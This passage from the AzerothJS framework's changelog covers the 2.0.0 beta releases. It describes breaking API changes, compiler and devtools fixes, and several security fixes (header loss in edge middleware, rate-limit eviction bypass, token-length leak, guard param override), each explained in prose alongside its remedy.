client" - so a new project that ran the documented `npm run build && npm start` got the
development app and a 404 on `/`. The file no longer sets `NODE_ENV`, and an unset value now
resolves to production rather than development: `azeroth dev` already declares development for
its children, so anything that did not come from the dev command is a deploy. That direction is
also the safe one, since a deployment that forgot the variable used to open dev-only gates.
Reproduced from a fresh scaffold against packed tarballs (404 before, 200 after, with
`npm run dev` still reporting `development` and attaching the bridge).

### Fixed (release) - a stale build artifact could be published

Five packages - `devtools`, `eslint-plugin`, `kit`, `language-server`, `typescript-plugin` -
had no `prebuild` clean, and `release.mjs` runs locally where `dist/` survives between builds,
so a file deleted from source kept its compiled artifact and `npm pack` shipped it. Reproduced
by planting `dist/__stale-probe.js` in `kit` and watching it arrive in the tarball. They now
run the same `clean` step the other ten already used, and a guard asserts that every published
package shipping `dist` has one.

### Fixed (http) - edge middleware silently dropped every header set through `response.headers` - SECURITY

A response holds its headers in one of two places: the record it was constructed with, or the
`headers` view once anything touches it. `PayloadResponse.withHeaders` - which EVERY edge
middleware calls - rebuilt from the construction-time record alone, so the moment a single
middleware ran, everything written through the standard `response.headers.set/append` API was
discarded. `raw()` handled this correctly one method above; the two answered the same question
differently, and only one of them was right.

Reproduced on Node and Bun alike, through `pipeline(app, requestId())` - the shape every
scaffolded template ships:

```
BARE   cache-control: no-store | x-custom: kept | cookies: 2
PIPED  cache-control: null     | x-custom: null | cookies: 0
```

So a login that set a session cookie, or a handler that set `Cache-Control: no-store` on a
sensitive reply, lost it in production while every in-process test still passed. The cookie
loss is loud (auth visibly breaks); the `no-store` loss is the dangerous one, because the
response stays correct and merely becomes cacheable by browsers and proxies.

Both methods now read one private helper, so a third cannot answer it differently again.

### Added (http) - `toFetchHandler` bridges the kernel to Bun, Deno, Workers and Vercel Edge

The kernel's `app.handle` returns a `PayloadResponse` - a deliberate optimisation, measured at
**35x cheaper than `new Response()` on Node** - which satisfies `instanceof Response` so nothing
in user code can tell. But a standard Fetch host checks the internal slot, not the prototype:
`Bun.serve` answered `Expected a Response object` and `Deno.serve`, `must be a Response
constructed via the Response constructor in this realm`. The framework could not serve on
either, for any route.

`toFetchHandler(app)` materialises kernel responses into native ones at that single boundary
and passes an already-native response (a stream, an `sse()` body) straight through:

```ts
export default { fetch: toFetchHandler(app) };   // Workers, Vercel Edge
Bun.serve({ fetch: toFetchHandler(app) });
Deno.serve(toFetchHandler(app));
```

Materialising costs only 1.2x on Deno and 2.4x on Bun - both runtimes have cheap `Response`
constructors - and Node never calls it, so its fast path is untouched. `toNativeResponse` is
exported for anyone bridging by hand.

An earlier release removed `toFetchHandler` as BREAKING on the grounds that it "was
`app.handle.bind(app)` and nothing else". That was true and precisely the bug: neither form
worked on the runtimes it advertised. The guard that should have caught it asserted only
`.status` and `.json()` - both of which the broken value satisfies - so it passed while the
claim was false. It now asserts what a host actually enforces, and `runtime-compat.spec.ts`
runs real Bun and Deno servers over real sockets, skipping honestly when a runtime is absent.

### Fixed (http) - a rate-limited client can no longer clear its own counter - SECURITY

`MemoryRateStore` evicted the oldest bucket when it hit its entry cap, and eviction is
indistinguishable from forgiveness: an attacker who can mint keys - a forged
`X-Forwarded-For`, an IPv6 /64 - could burn their allowance, spray `maxEntries` fresh
keys until their own bucket was dropped, and come back with a clean counter. Reproduced
against the real store: limited, churn, unlimited.

Eviction now skips any bucket that is over its limit and gives up only expired or
under-limit ones, and when nothing is safe to drop the store fails CLOSED - the new key
is refused rather than paid for with someone else's enforcement. Buckets also move to
the back of the map on every hit, so the scan really does start at the least-recently-hit
end (`Map.set` on an existing key does not reorder it, so a continuously-active client
used to sit permanently first in line).

### Fixed (http) - one failing SSE producer no longer takes the server down

With no `onError`, a producer's throw was re-thrown inside `queueMicrotask`. A microtask
throw is an uncaughtException, and its default disposition exits the process - so a
single handler's rejected query killed every other live connection. The default observer
now writes to stderr and ends that one stream; `onError` still overrides it.

### Fixed (http) - `shutdown()` no longer leaves a timer running

The drain raced a 10ms poll against the grace deadline and cleared only the poll, and
only on the branch where the drain won. If the deadline won, the poll ran forever and
nothing could end the process on its own; if the drain won, the abandoned grace timer
held the event loop open for its full duration (10s by default) after `shutdown()`
resolved. Both timers are now cleared on either outcome.

### Fixed (devtools) - the bridge answers 403, never 500, for a malformed token - SECURITY

The token gate compared `String.length` (UTF-16 code units) and then handed
`timingSafeEqual` the UTF-8 buffers, so a token of equal code-unit but unequal byte
length passed the guard and made the comparison throw - surfacing as 500 where every
honest mismatch is 403. The peer gate admits any loopback browser and the Origin check
runs after the secret, so any page the developer had open could binary-search the
token's length off that difference. Lengths are now compared as bytes.

### Fixed (compiler) - `azeroth/unsafe-narrow-in-show` stops recommending syntax that does not compile

The warning told authors to rewrite `<Show when={ guard() }>` children as the render
callback `{ (value) => ... }` - a form `azeroth/callback-children-removed` rejects as a
hard error, so following the compiler's own fix-it broke the build. It now points at
`let={ value }`, and the suppression that used to exempt the callback form (dead for any
program that can compile) keys on the binding attribute instead.

### Fixed (devtools) - the Server tab reconnect budget is bounded again

A bridge that accepted the upgrade and dropped it immediately - its `onConnection` threw,
a proxy answered - refilled the retry budget on every handshake, so the panel reconnected
forever at the shortest delay. The budget now refills on a delivered session, which is
the proof a handshake alone is not.

### Fixed (compiler) - the dependency scanner sees `.azeroth` modules, so the first load stops gambling

Vite's optimizer only crawls modules it can read, and its scan runs outside the normal
plugin pipeline - so an app whose entry is `.azeroth` was externalized at scan and had
NOTHING pre-bundled. Every dependency was discovered at runtime instead, and after any
cache invalidation (a fresh install, a lockfile change) the mid-session re-bundle could
invalidate an in-flight `await import('@azerothjs/devtools')`, killing the panel with
`error loading dynamically imported module` on the first page load.

The plugin now registers `.azeroth` with `optimizeDeps.extensions` and joins the scan
through `optimizeDeps.rolldownOptions.plugins` with a shim that runs the real
`generateModule` lowering - the scanner sees the same imports the served module will
have, the injected `azerothjs/internal` included, so dependencies reached by import from
the entry - the literal dynamic devtools import too - are pre-bundled before the browser
asks. Modules reached only through `import.meta.glob` are still discovered at runtime:
vite's scan-time glob expansion skips non-JS ids, and reimplementing it here would mean a
second copy of vite's own resolution. Vite recovers on first use, so an island registry
built the idiomatic way costs one re-optimize in dev, never a failure. A file that fails
to compile degrades to an empty scan module; the transform hook still reports its real
error with full diagnostics. Both wirings are additive over user config.

### Fixed (devtools) - a bridge URL that never opened is forgotten, not retried on every load

The panel remembers a working bridge URL so a dev-server restart reconnects by itself, but
it kept remembering one that had never connected. That key is per-ORIGIN and every Vite
project shares `localhost:5173`, so the token from the last project stayed behind and each
new one opened with a 403 in its console - on every load, forever, because nothing cleared
it. A URL that never opened now gets dropped when the attempt settles, so the next load is
silent; a URL that did open is still remembered, and the address stays in the bar for the
session so a typo is still correctable.

### Fixed (devtools) - a tokenless bridge URL is never attempted and never persisted

Older panels persisted whatever bridge URL was attempted - including the tokenless
ones `installDevtools({ server })` produces - and that stored junk outlives the fix
that stopped attempting them: any origin that ever ran an old panel still carried a
URL that can only ever 403. The invariant now holds at the storage boundary too:
the manual Connect neither attempts nor stores a target without a `token=`, and a
legacy tokenless entry found in storage is purged on read, so every poisoned
profile heals itself the next time the panel opens.

### Fixed (create-azeroth) - the Tailwind fullstack scaffold demonstrates the stream route it serves

`--tailwind` overlaid a `home` page written before the `stream` keyword existed, so a
project scaffolded that way shipped a working `/api/assistant` SSE route with nothing on
the page to reach it - the plain fullstack template's assistant panel was simply absent.
The overlay now carries the same demo in its own styling. Its guest-book row also had an
indentation the markup lint flagged on a freshly generated project.

### Changed (compiler) - the dev logger lets the optimizer's re-bundle notices through

`optimized dependencies changed. reloading` and `Re-optimizing dependencies because
lockfile has changed` were swallowed with the rest of vite's info chatter - so when a
re-bundle DID invalidate module URLs, the resulting failure looked like an app bug with
no explanation. Those two lines now render (dim, house-styled); the scan-time hints
stay quiet.

## [2.0.0-beta.2] - 2026-08-06

### Fixed (devtools) - the Server tab reconnects itself, and says what went wrong

- **A dropped bridge stayed dropped.** The link had no retry at all: `onclose` set a status
  and stopped, and the panel's auto-connect was a one-shot latch that only fired from
  `idle`. Every dev-server restart left the tab dead until someone clicked Connect.

  It now retries - but only for a url that has ALREADY opened once. That single fact is the
  whole design: an accepted upgrade proves the token, path and origin are good, so a later
  drop is a restart and worth waiting out; a url that never opened is a wrong token or a
  wrong address, and retrying it would hide the mistake behind a spinner. The browser cannot
  distinguish these from the socket itself - a refused upgrade never becomes a WebSocket and
  carries no status to script - so this history is the only signal available, and it lives
  in the client because the client is what outlives the restart.

  Retries are bounded (10 attempts, 300ms doubling to a 5s cap) so a server that stays down,
  or a token rotated under a live panel, settles into a terminal state instead of looping.
  Disconnect and dispose cancel pending work; a manual Connect clears the budget.

- **The Server tab now names the situation** rather than repeating setup instructions: it
  distinguishes reconnecting, a proven url that stopped answering (backend down, or
  `DEVTOOLS_TOKEN` changed), and a url that never worked.

### Fixed (devtools, create-azeroth) - the devtools bridge survives a restart

- **The bridge secret was minted per boot, so it expired on every file save.** The
  scaffolded server called `crypto.randomUUID()` at startup and logged the URL; the panel
  remembers that URL, but `node --watch` restarts the server on every edit and the next
  boot minted a different secret - so the bridge worked once and then answered 403 for the
  rest of the session. A secret both halves must share cannot have a lifetime shorter than
  the thing that remembers it.

  The token is now READ from `DEVTOOLS_TOKEN` rather than minted, so it is the same across
  restarts, and `create-azeroth` generates one per project into the gitignored `.env` -
  a fresh scaffold has a working bridge with no setup step and no secret in git. An unset
  token means the bridge does not attach, with a line saying so, instead of a boot crash.

  The framework's own `@example` taught the per-boot form, which is how it reached every
  template and application; it now teaches the stable one and says why.

### Changed (http) - `routes.with(...)` ADDS guards; `routes.only(...)` is the one way to drop them - BREAKING

- **Adding a guard could silently remove authentication.** `routes.with(throttle)` on a
  feature declared `feature('/admin', [requireAdmin], ...)` REPLACED the chain, so the
  route that asked for a rate limit lost its authentication - a 200 for an
  unauthenticated caller. `routes.with(a).with(b)` silently dropped `a` as well. The
  semantics were documented and test-pinned, so nothing was lying; the model itself made
  the dangerous edit the cheap one to type, while the identically-named `app.with` in the
  same package accumulates.

  `routes.with(...)` now ADDS to the feature's chain and accumulates across calls - a
  route can only ever gain protection through it. Dropping inherited protection has its
  own name, `routes.only(...)`, and `routes.only()` with no arguments is the deliberate
  unguarded opt-out (a sign-in route IS the way in). `grep -rn 'routes.only'` is now the
  complete inventory of every place a feature's guarantee stops.

  **Migration**: a `routes.with(...)` that re-stated the feature's own guards to keep them
  drops those repeats; a `routes.with(...)` that MEANT to replace the chain becomes
  `routes.only(...)`; `routes.with()` (no arguments) becomes `routes.only()`.

- **A declaration now carries its complete chain.** The builder resolves inheritance as
  each route is written - where both the feature chain and the route's own additions are
  known - instead of leaving "absent means inherit" to be re-derived at registration.

- **A guard can no longer overwrite `request`, `params` or `url`.** The feature-guard
  runner merged additions with a bare `Object.assign` while claiming to mirror the
  kernel's middleware composition, so a guard returning `{ params: { id: 'admin' } }`
  replaced the path params a handler authorises on - a request for `/users/alice`
  executed as `admin`. Both paths now share one merge with one protected-key rule.

### Fixed (azerothjs, compiler) - SVG regions paint from a template, and a `<For>` row must be one element

- **A template rooted at an SVG child parsed as HTML and never painted.** `tmpl()` builds a
  region by setting `innerHTML`, and the HTML fragment parser enters foreign content only at
  `<svg>`/`<math>` - so a region whose root is `<g>`/`<path>` (what a `<For>` row or a nested
  region serializes to) cloned as an `HTMLUnknownElement` with no geometry, while the SAME
  component rendered correctly under SSR and hydration, which go through `h()`. One artifact,
  two DOMs. `tmpl()` now parses such a region inside its container and unwraps the result, and
  the tag-to-namespace knowledge `h()` and `tmpl()` share lives in one module instead of one
  of them. This is why wrapping a row in `<g>` did not work as a workaround; it does now.

- **A `<For>` row rooted at a component or at control flow is now rejected at compile time -
  BREAKING.** The reconciler tracks and moves rows by element identity, so such a row handed it
  a `DocumentFragment`: the fragment empties itself into the DOM on first insert, then every
  later reconcile diffs against an empty detached node and the list blanks itself. First paint
  looked right, which is why it shipped unnoticed in two applications. The contract existed
  only as a runtime doc comment; nothing enforced it, and the `let=` migration had removed the
  last place TypeScript could have caught it. `azeroth/for-row-shape` now rejects it with the
  fix in the message. **Migration**: wrap the row in an element - `<li>`, `<div>`, or `<g>`
  inside SVG - and put the control flow inside it.

### Added (http, kit) - the api manifest can ride the page instead of a round trip

- `manifestScript()` / `readManifest()` (`@azerothjs/http/api`, and the browser-safe
  `/api/shared`): the manifest as an inert JSON script tag, the same discipline as the
  router's loader handoff. `mountPages(app, { ..., manifest: manifestOf(api) })` embeds it
  into every served page and the client reads it synchronously - no `/api/_manifest` fetch
  blocking module evaluation on the hydration path. Pages without the tag (vite dev,
  prerendered files, non-kit servers) fall back to the fetch, which is unchanged.
- **A client built over an empty or stale manifest now fails at the CALL, not at the
  property access.** `client.things.list()` on a manifest missing `things` threw a bare
  `Cannot read properties of undefined`; it now throws an error naming the group and the
  likely cause. The scaffolded template also stops taking the whole module graph down when
  the API half is unreachable at boot.

### Changed (create-azeroth, devtools, http) - the real logo replaces the triangle stand-ins

- **Templates**: every scaffolded app's brand element renders the logo (a 22px
  rounded tile from the template's own `public/favicon-32.png`) next to the app
  name, replacing the `&#9650;` glyph - all six template/overlay variants.
- **Devtools**: the launcher pill and the panel header carry the mark as an inline
  data URI (the package ships no asset files and the panel makes no network
  requests). The header keeps the "AzerothJS" wordmark. The long-broken
  `assets/devtools-panel.png` README screenshot now exists - captured from a live
  session.
- **http API explorer**: the sidebar mark is the logo and both served pages (house
  explorer + Scalar shell) gain a data-URI favicon - still zero external requests.
- **JetBrains**: dark-marketplace `pluginIcon_dark.svg` added; the README header
  uses the standard 13 KB tile instead of the 858 KB master.
- Terminal banners deliberately keep the `▲` glyph - terminals render text.

### Added (compiler, logger, create-azeroth) - one dev terminal for the whole fullstack session

- **Browser logs reach the dev terminal.** The vite plugin turns on vite's
  `server.forwardConsole` transport for every dev serve (console.warn/error plus
  uncaught errors and unhandled rejections with source-mapped stacks; it previously
  defaulted on only under an AI agent) and restyles the relayed lines into a
  rate-limited `client` lane - `14:32:12 x client  Uncaught TypeError: ...`. The
  new `clientLogs` plugin option controls it: `'errors'` (default), `'all'` (adds
  console.log/info), `false`. A user-configured `server.forwardConsole` wins.
- **The framework owns vite's dev output.** The plugin injects a vite
  `customLogger` for dev serves (never when the app configured its own, never for
  builds): vite's identity block and shortcut hints are dropped, HMR updates and
  page reloads become one dim house-styled line, warnings/errors pass through
  byte-intact, and `clearScreen` is a no-op. The azeroth banner now carries the
  version, the bound `Local`/`Network` URLs, and the vite version - one identity
  block instead of two. When stdout is piped (the `azeroth dev` conductor), the
  URL lines pass through instead so the conductor's ready frame still harvests
  them.
- **`terminalSink()`** (`@azerothjs/logger`): the terminal half of a tee - pretty
  on a dev TTY or under `AZEROTH_LOG=pretty`, byte-clean NDJSON when piped or in
  production, the console face in a browser. `fileStream`/`fileSink` accept a
  `URL` target (`new URL('../logs/', import.meta.url)`) so the log folder anchors
  to the package instead of the process cwd.
- **The scaffolded servers tee.** The backend and fullstack templates log through
  `teeSink(terminalSink(), fileSink(...))` - pretty request/domain lines on the
  terminal AND clean NDJSON under `logs/`, in every mode - wire `onError` so 5xx
  stacks land in the terminal, and their `Listening` line carries the URL, which
  completes the `azeroth dev` ready frame for the api half (it previously
  degraded, 10 s late, to web only).

### Fixed (logger) - `AZEROTH_LOG` could corrupt an NDJSON log file with ANSI prose

- **The env face override now targets the ambient terminal only.** `azeroth dev`
  injects `AZEROTH_LOG=pretty` + `FORCE_COLOR=3` into child processes; in an app
  logging to `fileStream('logs/')` the override repointed the FILE to the pretty
  face and `FORCE_COLOR` colored it - human sentences and raw escape codes inside
  `.ndjson` files that collectors must parse (observed live in a scaffolded
  fullstack app). A logger built over an explicit `stream` now keeps its
  code-chosen face regardless of environment; the level component still applies.

### Changed (azerothjs, compiler, language-server) - control-flow values are named bindings - BREAKING

- **`<Show>`, `<Match>` and `<For>` declare their subtree names with `let=` / `index=`; the
  render-callback child is gone.** The callback leaked the mechanism: its parameter was an
  ACCESSOR, nothing in the syntax said so, and the language already hides exactly that
  everywhere else - `state`, `derived`, and `<For>`'s own row parameters all read bare because
  the compiler emits the call. Three shapes expressed one concept (Show's optional arity-1
  callback, For's mandatory two-parameter callback, and Match, which narrowed `when` but bound
  nothing at all). A binding attribute is now the single shape, and a declared name reads like
  every other reactive name.

  ```azeroth
  <Show when={ user() } let={ user }>
      <p>Welcome, { user.name }</p>
  </Show>

  <For each={ items() } key={ (item) => item.id } let={ item } index={ i }>
      <li>{ i + 1 }. { item.label }</li>
  </For>
  ```

  The RUNTIME contract is unchanged - the attributes compile to the same value callback, so the
  manual API (`Show({ when, children: (v) => ... })`) and user components' render props are
  untouched. Migration is mechanical: move the parameters onto the tag and drop the accessor
  calls (`user()` -> `user`).

- **The bound name now has a real type.** The callback's parameter was widened to `any` by the
  editor projection, which is why every real usage carried a hand-written annotation. The
  binding projects through a typed adapter instead, so the name INFERS from `when`/`each` with
  its null narrowing intact, and rename, hover and go-to-definition resolve it as the genuine
  TypeScript binding it is.

- **`<Match>` gained the narrowed value it never had.** Its children may now be a value callback
  under the same contract as `Show`'s - pull-derived, so a read cannot observe a stale value -
  which is what lets `<Match when={...} let={...}>` exist.

- Diagnostics reject a non-identifier or reserved-word binding, `let` and `index` declaring the
  same name, and a render-callback child on the three control-flow tags. A zero-argument thunk
  child (`{ () => ... }`) is untouched: it binds nothing.

### Fixed (eslint-plugin) - `--fix` is structurally safe on `.azeroth` files

- **A BOM file could be corrupted by a whitespace-only autofix.** ESLint's fixer works in
  BOM-STRIPPED offset space (its SourceCode removes a leading U+FEFF before rules see the
  text), but processors receive the raw text - so every fix offset the azeroth processor
  computed drifted one character on BOM files, and an indent fix ate the `<` of the tag it
  meant to indent, cascading into mismatched closing tags. The processor now strips the BOM
  at its entry point, putting the whole pipeline in the applier's coordinate space.

- **Structural guarantee: `--fix` now produces valid markup or refuses to fix.** Before the
  processor returns fixable messages, it applies the candidate fixes to a scratch copy and
  compares the markup skeleton (tag structure and nesting) against the original; on any
  difference the fixes are stripped and the findings survive report-only. A wrong fix costs
  an autofix, never a file - for this bug's whole class, not just the found instance.

### Fixed (devtools) - go-to-file opened the right file at the wrong line

- **Creation-line attribution used raw stack positions.** `Error.stack` is never
  source-mapped - frames carry positions in the transformed module Vite serves - and the
  agent pasted those generated line numbers onto the `.azeroth` source path, so go-to-file
  landed on a divider comment or a neighboring declaration instead of the node's creation
  site. The agent now resolves each creation frame through the module's served source map
  (fetched and decoded once per module URL, asynchronously off the creation hot path) and
  patches the node's location when the mapped position arrives; an unresolvable map keeps
  the raw position, so attribution can only get more precise. `state`/`derived`/`effect`
  nodes now open on their declaration lines, markup binding effects on their markup.

### Fixed (azerothjs) - `<Show>`'s narrowed accessor could hand its branch a null seed

- **A value callback could observe the null SEED while `when` was already truthy**, crashing any
  child that dereferenced it during construction. `driveShow` split the narrowed value (an
  effect) from the truthiness decision (a memo) into two independent subscribers of the same
  producers, and depended on the effect being notified first - an ordering the graph never
  promises. It held only for a `<Show>` constructed at top level: effects created during a write
  wave defer their first run, so a `<Show>` built inside any post-mount branch (a flipped
  `<Show>`, a `<Transition>` enter, a late `<For>` row) had its subscriber order permanently
  inverted. The narrowed value is now PULL-derived from a single memo, so a read recomputes from
  the same `when` state the branch decision observed and the seed is unreachable from a mounted
  branch, whatever the construction context. Hydration shares the path and inherits the fix.

## [2.0.0-beta.1] - 2026-08-02

### Changed (azerothjs, compiler, language-server, eslint-plugin) - one owner for markup semantics - BREAKING

- **Every markup rule now has exactly one owner: `azerothjs/semantics`.** An adversarial audit
  proved the language's rules were re-decided independently by the compiler, the DOM renderer, the
  SSR serializer, and the editor projection - and where they disagreed, the meaning of a program
  was chosen by whichever render mode happened to run. The new zero-dependency module owns the
  handler classifier, the bind write-back rule, the content/void/DOM-property tables, the builtin
  and event vocabularies, and the RULE MESSAGE TEXT itself; the runtime consumes it internally,
  the compiler, language server, and ESLint plugin import it, and the two artifacts that cannot
  import (the TextMate grammar, the JetBrains handler) sit behind a drift-guard test.

- **The host `on*` namespace is reserved for event handlers.** `onclick={save}` used to mean four
  different things: client render INVOKED the handler once at mount (or crashed on its return
  value), the server silently dropped it, and hydration attached a listener - with no diagnostic
  anywhere. Handler-form names (`on` + non-lowercase third character) denote events; every other
  `on*` spelling is a compile error carrying the mechanical rename (`onpaste` -> `onPaste`), and
  `h()` and the serializer refuse the same names with the same rule text. The lint's KNOWN_EVENTS
  allowlist is deleted - the rule is shape-derived, so it cannot lag the platform. The rule
  immediately found a real bug: `VirtualList` passed lowercase `onscroll` and had been silently
  losing its scroll handler on the server. Component props are untouched - a component attribute
  is a verbatim props key in every spelling.

- **ONE event-attachment model in every mode.** The template path delegated bubbling events to a
  document dispatcher while `h()`, hydration, and fragment-rooted compiled output attached direct
  listeners - so the same click behind a third-party `stopPropagation()` listener died on a
  client-rendered route and fired on the hydrated one. `attachEvent` is now the single wiring
  path (delegated set at the document, per-element otherwise, nullish/false = no handler, any
  other non-function throws), the `delegate` flag no longer exists, and the compiled wire format
  emits canonical handler-form keys (`onClick:`) - prebuilt `.azeroth` artifacts must be
  recompiled. Verified in real Chromium: client-rendered and hydrated trees are now suppressed
  identically.

- **Content properties own the element's content, void elements own none.** `innerHTML` plus
  children rendered three different DOMs across modes depending on the ROOT SHAPE of the
  component; both `innerHTML`/`textContent`-plus-children and void-element children are now
  rejected programs - at compile time for markup, and by the identical error from `h()` in every
  mode. The void rule also replaces the old failure, where `<input>text</input>` leaked
  `text</input>` into the emitted module as garbage code blamed on the author as an unrelated
  syntax error.

- **The editor can no longer bless a program the build rejects.** Duplicate attributes, duplicate
  props (including `bind:`'s claimed keys and the children collision), reserved names, and the
  content rule moved from lowering throws into `diagnoseModule` - one implementation that now
  reaches the build gate, the language server's diagnostics, `azeroth-tsc`, and the ESLint
  processor with the same codes, messages, and spans; the deep walker also covers markup embedded
  in expression holes and module-scope helpers. GRAMMAR 6.6 was rewritten LAST, from the shipped
  rules, and names the new cross-mode conformance suite (client render, SSR + hydration, and
  manual `h()` asserted against each other) as its executable form - 13 of its cases failed
  against the old implementation; all pass now.

### Changed (http) - BREAKING

- **`app.use` now takes edge middleware too, so applying a rate limit no longer costs you your
  App.** `rateLimit`, `cors`, `securityHeaders` and `requestId` wrap the whole dispatch - they must,
  because a limiter has to refuse before a route is matched and a preflight has to be answered for
  paths that have no route. They were therefore un-passable to `use`, and an application wanting one
  built `pipeline(app, ...)` and passed THAT around instead of its `App`, so anything downstream
  needing `app.get` had to be wired first. Three independently-built applications hit this; the
  error names a missing `handle` on `RequestContext`, which does not say "wrong middleware kind".

  The four wrappers are now branded (`edge()`, `isEdge()`), so one verb takes both kinds and the
  framework did not grow a third. An application's own wrapper opts in with `edge(...)`; an
  unbranded one is still rejected, because the ambiguity the brand removes would come straight back.

  Composition order matches `pipeline` exactly - first registered is outermost - and a test now
  pins the two paths against each other, because they disagreed during development and a security
  header's position must not depend on which API applied it.

### Changed (http) - one concept per job, cross-package - BREAKING

- **ONE logger in the framework.** `@azerothjs/http`'s `createMinimalLogger` redeclared the
  entire logging contract beside `@azerothjs/logger` - `LogLevel`/`LogRecord`/`LogSink`/`Logger`
  duplicated with DIFFERENT rank numbers, an error serializer without the real one's
  cause-chain safety, and a default sink whose NDJSON disagreed with `ndjsonSink` on the key
  name (`message` vs `msg`) and the time type (ISO vs epoch) - one process using both packages
  emitted two log dialects. Every template and every application built on the framework already
  used `createLogger`; the minimal twin's only consumer was its own test. It is gone, with its
  four types. `logRequests` stays (nothing equivalent exists) and now demands only the
  structural minimum it writes through (`RequestLogger`: `info` + `error`), which `createLogger`
  and any five-line adapter satisfy. The kernel itself never logs - it observes.

- **ONE issue shape.** `{ path, code, message }` was declared five times across http and the
  api layer; `@azerothjs/schema`'s `Issue` is now the single declaration, imported type-only
  everywhere else. `ValidationIssue` is gone from the http surface - it was `Issue` under a
  second name. The wire envelope is likewise spelled in one function, so the pre-encoded 404
  literal and the real serialization path cannot drift.

- **`readValidated` accepts any Standard Schema validator.** The kernel's boundary reader and
  the api layer's `register` now run the SAME unification (`safeParse` fast path, `~standard`
  fallback), living in one place. A zod/valibot/arktype schema handed to `readValidated` is a
  422 with the flat field map, exactly as a native schema is.

### Added (compiler, azerothjs, language-server) - host `ref` gets the full contract, not just a type

- **`ref={ ... }` on a host element now types its value from the tag AND its namespace, under the
  runtime's own value rule.** The projection emitted the value untyped (implicit `any`, hand
  annotations nothing checked), so a first cut added an `AzerothRef<'tag'>` satisfies - and an
  adversarial audit of that cut found the type transcribed the wrong contract. The shipped design
  derives both halves from their owners:
  - the VALUE rule is `applyRef`'s exact accepted set - a callback, a `createRef()` box, or
    null/undefined/false for "no ref" (the handler convention, so `ref={ open && cb }` needs no
    ternary). `AzerothHandler` now encodes the same nil tolerance the GRAMMAR always documented
    and `attachEvent` always implemented - the gate used to reject `onClick={ open && fn }`, a
    program the specification blesses;
  - the ELEMENT type follows the markup namespace, the same rule the HTML parser applies: `<a>`
    inside `<svg>` is an `SVGAElement` (the HTML-map-first lookup certified `e.href = "x"`, which
    throws at mount), `<mi>` inside `<math>` is a `MathMLElement` (the HTML fallback certified
    `e.click()`, which threw in Chromium - MathML is the parser's other foreign branch, with the
    text integration points `mi`/`mo`/`mn`/`ms`/`mtext` and literal-encoded `annotation-xml`
    re-entering HTML), `<foreignObject>` children return to HTML, HTML tag lookups lowercase
    (`<dIv>` is a div), and unknown or custom-element tags give the context's base element -
    the old `Element` fallback rejected the correct annotation on every custom element.
- **A bare or string-valued host `ref` is a compile error** (`azeroth/ref-value`): it can never
  receive the element, and the clone path stamped a literal `ref` attribute into the document
  while SSR dropped it - a mode divergence now closed by rejection. Dynamic garbage
  (`ref={ someString }`) throws one rule text from the client renderer and the serializer alike,
  exactly as handler values do; it used to be silently swallowed.
- **`createRef` boxes any element** (`Ref<T extends Element>`): the runtime always did; only the
  type bound forbade `createRef<SVGCircleElement>()`.
- **A refused ref is reported as a ref failure** (`azeroth/ref-type`) in the azeroth-tsc gate and
  the editor - both had hard-coded "a 1360 is always a handler" and labeled ref failures "Event
  handler must be a function". The classifier is exported beside the decl that owns the name, so
  the three consumers cannot drift.
  On a component tag `ref` stays an ordinary prop throughout.

### Fixed (azerothjs) - the render-safety gate refused inline SVG images

- **`data:image/svg+xml` is now accepted on `<img src>` and `<video poster>`.** The gate refused
  every SVG data URL on the grounds that an SVG document carries script - true where the browser
  loads it AS a document, but not in an image context, where the spec's secure static mode
  disables scripting, external references, and navigation. The blanket refusal broke legitimate
  inline vectors, EIP-6963 wallet icons among them (that standard REQUIRES the icon to be a data
  URI). The rule is now tag-aware: those two attributes accept it, and `<a href>`, `<iframe src>`,
  `<use xlink:href>`, `<video src>` and every other URL attribute still refuse it. Both writers
  pass the tag, so the DOM path and the serializer decide identically.

### Added (azerothjs + compiler) - markup-native `<Dynamic>`

- **`<Dynamic component={ ... }>` now works from markup, and accepts element TAG strings.**
  Two halves, found dogfooding an icon component. First: `component` joins the factory-prop
  set (like `fallback`), so markup emits the CALLABLE the runtime contract expects - a plain
  getter made the runtime invoke the resolved value itself, which called a component with no
  props or crashed on a non-function. Markup and the manual `Dynamic({ component: view })`
  API now present the same shape. Second: the getter may return a tag STRING (`'path'`,
  `'div'`), rendered through h()'s namespace-aware builder - which is what lets data-driven
  node lists (`[tag, attrs][]`, the lucide shape) project from markup instead of forcing the
  component down to hand-written h(). Pinned by a codegen spec (the factory emission) and a
  renderer spec (string tags land in the SVG namespace, swaps included).

  The full contract, pinned by a contract matrix in the renderer specs:

  - **The selection is memoized (Object.is).** The subtree is torn down and rebuilt only
    when the resolved value CHANGES; a dependency of the component expression re-firing
    to the same result (`count() > 0 ? 'ul' : 'p'` moving 1 -> 2) never disturbs the
    subtree or its state. This is Solid's exact shape; the equality gate is what makes
    teardown-on-rerun correct.
  - **`props` accepts a plain object OR a thunk - one contract.** Markup `props={ node[1] }`
    and `props={ () => bag() }` both work; both read untracked at the swap (the untrack
    wraps the property READ, so a bare-object markup getter evaluates there). An object is
    a caller-owned snapshot. A thunk is LIVE per property read, key set fixed per
    selection, and every read routes through the CURRENT `props` value - swapping the
    thunk itself (`props={ dark() ? darkProps : lightProps }`) is as live as the values
    inside one. A child tracking a prop in its own scope updates in place with no rebuild:
    the same delivery direct markup gives, and the same React, Solid, and Vue give
    dynamic children.
  - **Invalid selections fail loudly.** A truthy non-function/non-tag (a pre-created
    node, an object) throws a named `<Dynamic>` error instead of a cryptic
    "not a function" from deep inside an effect. Falsy values (null/undefined/false)
    all mean "render nothing" and recover.
  - **Factory emission is the COMPONENT's contract, never the prop NAME's.** Emission
    gates on the tag (`isFactoryProp`: the builtins plus `Routes`), so a USER component
    with a value prop merely called `fallback` or `component` receives the plain value,
    never a thunk.

  Composition is pinned by specs rather than argued: selecting `Portal` escapes inline
  flow AND the swap's branch dispose reaches the escaped DOM (owner disposal does too);
  a resource-backed component under explicit `Suspense` is the whole lazy() pattern -
  async never touches Dynamic, because suspension is declared on Suspense (`on:`), so a
  future `lazy(loader)` is a stable component identity and the memoized selection holds
  through loading; a TAG selection serializes on the server (bare-object props included)
  through the same string-mode h(); recursive self-selection works. The module doc
  carries the seven numbered INVARIANTS a reimplementation must preserve; everything
  else in the file is declared implementation detail. Static-literal selections remain
  open to constant folding in codegen - the callable contract carries the literal
  visibly, so that optimization needs no contract change.

### Fixed (compiler) - `<For>` rows, found by a real application

- **A `<For>` row rooted at a COMPONENT keeps its getter rewrite.** `(item) => <Card
  item={ item } />` takes the pass-through path - the row is not a clonable element
  template - and that path dropped the captured param span, so `rowItems` was never
  built for the child's emission. The visible failures were ugly in exactly the way a
  silent type hole is: the child component received the raw row GETTER (every property
